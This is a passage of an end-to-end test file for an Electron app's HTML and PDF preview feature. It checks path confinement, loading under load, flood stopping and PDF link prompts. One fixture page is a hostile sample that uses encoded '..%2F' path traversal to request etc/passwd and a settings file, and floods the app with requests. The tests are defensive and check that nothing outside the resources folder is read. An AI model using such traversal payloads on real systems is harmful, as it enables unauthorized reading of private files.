      ['gallery-1500.html', 1500],
    ] as const) {
      await openPreview(window, app, name);
      await expect.poll(() => inPreview(app, 'loaded'), { timeout: 20_000 }).toBe(count);
      await expect(window.locator('.html-modal [role="alert"]')).toHaveCount(0);
      await closePreview(window);
    }
    await openPreview(window, app, 'stream.html');
    await window.waitForTimeout(3000);
    await closePreview(window);
  } finally {
    await booted.cleanup();
  }
});

test('a hostile page makes the app follow no path outside, and read a file once', async () => {
  const booted = await bootWithResources({
    'pixel.png': PNG_1x1,
    'large.png': Buffer.concat([PNG_1x1, Buffer.alloc(1_000_000)]),
    // An encoded slash gets a path past the content policy.
    'greedy.html': `<!doctype html><script>
let settled = 0;
const ask = (address) => {
  const image = new Image();
  image.onload = image.onerror = () => (settled += 1);
  image.src = address;
};
ask('..%2F'.repeat(20) + 'etc%2Fpasswd');
ask('..%2Fsettings.json');
ask('long%2F'.repeat(4000) + 'one.png');
ask('pixel.png');
for (let i = 0; i < 300; i++) ask('large.png?' + i);
</script>`,
  });
  const { app, window, conceptionDir } = booted;
  try {
    await app.evaluate(() => {
      const fs = (process as any).getBuiltinModule('node:fs');
      const actual = fs.createReadStream;
      const reads = ((globalThis as any).__reads = [] as string[]);
      fs.createReadStream = (path: string, ...rest: unknown[]) => {
        reads.push(String(path));
        return actual(path, ...rest);
      };
    });
    await window.evaluate(() => {
      const told = ((window as any).__told = [] as string[]);
      (window as any).condash.onPageFiles(({ files }: { files: { path: string }[] }) =>
        told.push(...files.map(({ path }) => path)),
      );
    });
    await openPreview(window, app, 'greedy.html');
    await expect.poll(() => inPreview(app, 'settled'), { timeout: 20_000 }).toBe(304);
    const inside = ['pixel.png', 'large.png'].map((name) => join(conceptionDir, 'resources', name));
    const told = (): Promise<string[]> => window.evaluate(() => (window as any).__told);
    await expect.poll(told).toEqual(expect.arrayContaining(inside));
    expect([...new Set(await told())].sort()).toEqual(inside.sort());
    const reads = await app.evaluate(() => (globalThis as any).__reads as string[]);
    expect(reads.filter((path) => path.endsWith('large.png'))).toHaveLength(1);
    await expect(window.locator('.html-modal [role="alert"]')).toHaveCount(0);
  } finally {
    await booted.cleanup();
  }
});

test('a page that asks for very deep paths leaves main idle, open or closed', async () => {
  test.slow();
  const booted = await bootWithResources({
    // Inside the conception, and under the longest address that is kept. Most are as long as
    // Linux allows.
    'deep.html': `<!doctype html><script>
let settled = 0;
for (let i = 0; i < 500; i++) {
  const image = new Image();
  image.onerror = () => (settled += 1);
  image.src = 'a/'.repeat(i < 100 ? 5800 : 1950) + i + '.png';
}
</script>`,
  });
  const { app, window } = booted;
  /** Percent of one processor that main uses during a second. */
  const loadOfMain = (): Promise<number> =>
    app.evaluate(async () => {
      const before = process.cpuUsage();
      const start = performance.now();
      await new Promise((resolve) => setTimeout(resolve, 1000));
      const { user, system } = process.cpuUsage(before);
      return (user + system) / 10 / (performance.now() - start);
    });
  try {
    await window.evaluate(() => {
      (window as any).condash.onPageFiles(({ files }: { files: unknown[] }) => {
        (window as any).__followedCount = files.length;
      });
    });
    await openPreview(window, app, 'deep.html');
    await expect.poll(() => inPreview(app, 'settled'), { timeout: 20_000 }).toBe(500);
    await expect.poll(() => window.evaluate(() => (window as any).__followedCount)).toBe(500);
    await expect.poll(loadOfMain, { timeout: 15_000 }).toBeLessThan(50);
    await expect(window.locator('.html-modal [role="alert"]')).toHaveCount(0);
    await closePreview(window);
    await expect.poll(loadOfMain, { timeout: 15_000 }).toBeLessThan(50);
  } finally {
    await booted.cleanup();
  }
});

test('a page still loads files after it removed frames that were loading some', async () => {
  const booted = await bootWithResources({
    'pixel.png': PNG_1x1,
    // Slow enough to be still loading when its frame goes.
    'large.png': Buffer.concat([PNG_1x1, Buffer.alloc(2_500_000)]),
    'frames.html': `<!doctype html><script>
let after = 'not asked';
let rounds = 0;
const next = () => {
  document.querySelector('iframe')?.remove();
  if (rounds++ === 6) {
    const image = new Image();
    image.onload = () => (after = 'loaded');
    image.onerror = () => (after = 'failed');
    image.src = 'pixel.png?after';
    return;
  }
  const frame = document.createElement('iframe');
  frame.srcdoc = Array.from({ length: 200 }, (_, i) => '<img src="large.png?' + rounds + '-' + i + '">').join('');
  document.body.append(frame);
  setTimeout(next, 60 + rounds * 10);
};
addEventListener('load', next);
</script>`,
  });
  const { app, window } = booted;
  try {
    await openPreview(window, app, 'frames.html');
    await expect.poll(() => inPreview(app, 'after'), { timeout: 20_000 }).toBe('loaded');
    await expect(window.locator('.html-modal [role="alert"]')).toHaveCount(0);
    await closePreview(window);
  } finally {
    await booted.cleanup();
  }
});

/** Make main believe that the webview showing `ending` sends too much. */
const flood = (app: ElectronApplication, ending: string): Promise<boolean> =>
  app.evaluate(({ webContents }, end) => {
    const webview = webContents
      .getAllWebContents()
      .find((c) => c.getType() === 'webview' && c.getURL().endsWith(end));
    // Over twice the limit: the burst may fall across two of the one-second counts.
    for (let i = 0; i <= 2000; i++) webview?.emit('page-title-updated');
    return webview !== undefined;
  }, ending);

test('the message shows only in the window of the page that was stopped', async () => {
  const booted = await bootWithResources({
    'calm.html': '<!doctype html><p>calm</p>',
    'other.html': '<!doctype html><p>other</p>',
    'report.pdf': '%PDF-1.4\n% demo\n',
  });
  const { app, window, conceptionDir } = booted;
  try {
    await openPreview(window, app, 'calm.html');
    await window.evaluate(
      (address) => {
        const webview = document.createElement('webview');
        webview.setAttribute('src', address);
        document.body.append(webview);
        const stopped = ((window as any).__stopped = [] as number[]);
        (window as any).condash.onPreviewStopped((id: number) => stopped.push(id));
      },
      `condash-file://${join(conceptionDir, 'resources', 'other.html')}`,
    );
    await expect.poll(() => flood(app, 'other.html')).toBe(true);
    await expect.poll(() => window.evaluate(() => (window as any).__stopped.length)).toBe(1);
    await expect(window.locator('.html-modal .html-webview')).toBeVisible();
    await expect(window.locator('[role="alert"]')).toHaveCount(0);
    await expect.poll(() => flood(app, 'calm.html')).toBe(true);
    await expect(window.locator('.html-modal [role="alert"]')).toBeVisible();
    await closePreview(window);

    await window
      .locator('.resources-card', { hasText: 'report.pdf' })
      .locator('.resources-card-body')
      .click();
    await expect(window.locator('.pdf-modal .pdf-webview')).toBeVisible();
    await expect.poll(() => flood(app, 'report.pdf')).toBe(true);
    await expect(window.locator('.pdf-modal [role="alert"]')).toContainText('stopped this page');
    await expect(window.locator('.pdf-webview')).toHaveCount(0);
    await mkdir(SHOTS, { recursive: true });
    await window.screenshot({ path: join(SHOTS, 'stopped-pdf.png') });
  } finally {
    await booted.cleanup();
  }
});

/** One page, covered from edge to edge by a link to `address`. */
function linkedPdf(address: string): string {
  const objects = [
    '<< /Type /Catalog /Pages 2 0 R >>',
    '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
    '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Annots [4 0 R] >>',
    `<< /Type /Annot /Subtype /Link /Rect [0 0 612 792] /A << /S /URI /URI (${address}) >> >>`,
  ];
  let text = '%PDF-1.4\n';
  let table = '0000000000 65535 f \n';
  objects.forEach((object, index) => {
    table += `${String(text.length).padStart(10, '0')} 00000 n \n`;
    text += `${index + 1} 0 obj\n${object}\nendobj\n`;
  });
  const size = objects.length + 1;
  return (
    `${text}xref\n0 ${size}\n${table}` +
    `trailer << /Size ${size} /Root 1 0 R >>\nstartxref\n${text.length}\n%%EOF\n`
  );
}

test('a link in a PDF asks first, and Escape after a click in the PDF closes it', async () => {
  const address = 'https://example.com/from-pdf';
  const booted = await bootWithResources({ 'linked.pdf': linkedPdf(address) });
  const { app, window } = booted;
  try {
    await sendMenu(app, 'show-resources');
    await window
      .locator('.resources-card', { hasText: 'linked.pdf' })
      .locator('.resources-card-body')
      .click();
    const viewer = window.locator('.pdf-modal .pdf-webview');
    // Nothing tells when the page is drawn: click until its link answers.
    await expect(async () => {
      await viewer.click();
      await expect.poll(async () => (await askedQuestions(app)).length, { timeout: 1000 }).toBe(1);
    }).toPass({ timeout: 20_000 });
    expect((await askedQuestions(app))[0].detail).toContain(address);
    expect(await openedAddresses(app)).toEqual([]);
    await answerQuestion(app, CANCEL_BUTTON);
    expect(await openedAddresses(app)).toEqual([]);

    // Sent to the contents that really have the focus, so the key takes the user's route.
    const focusedContents = await app.evaluate(({ webContents }) => {
      const focused = webContents.getFocusedWebContents();
      focused?.sendInputEvent({ type: 'keyDown', keyCode: 'Escape' });
      return { type: focused?.getType(), address: focused?.getURL() };
    });
    expect(focusedContents.type).toBe('webview');
    expect(focusedContents.address).toMatch(/linked\.pdf$/);
    await expect(window.locator('.pdf-modal')).toHaveCount(0);
  } finally {
    await booted.cleanup();
  }
});
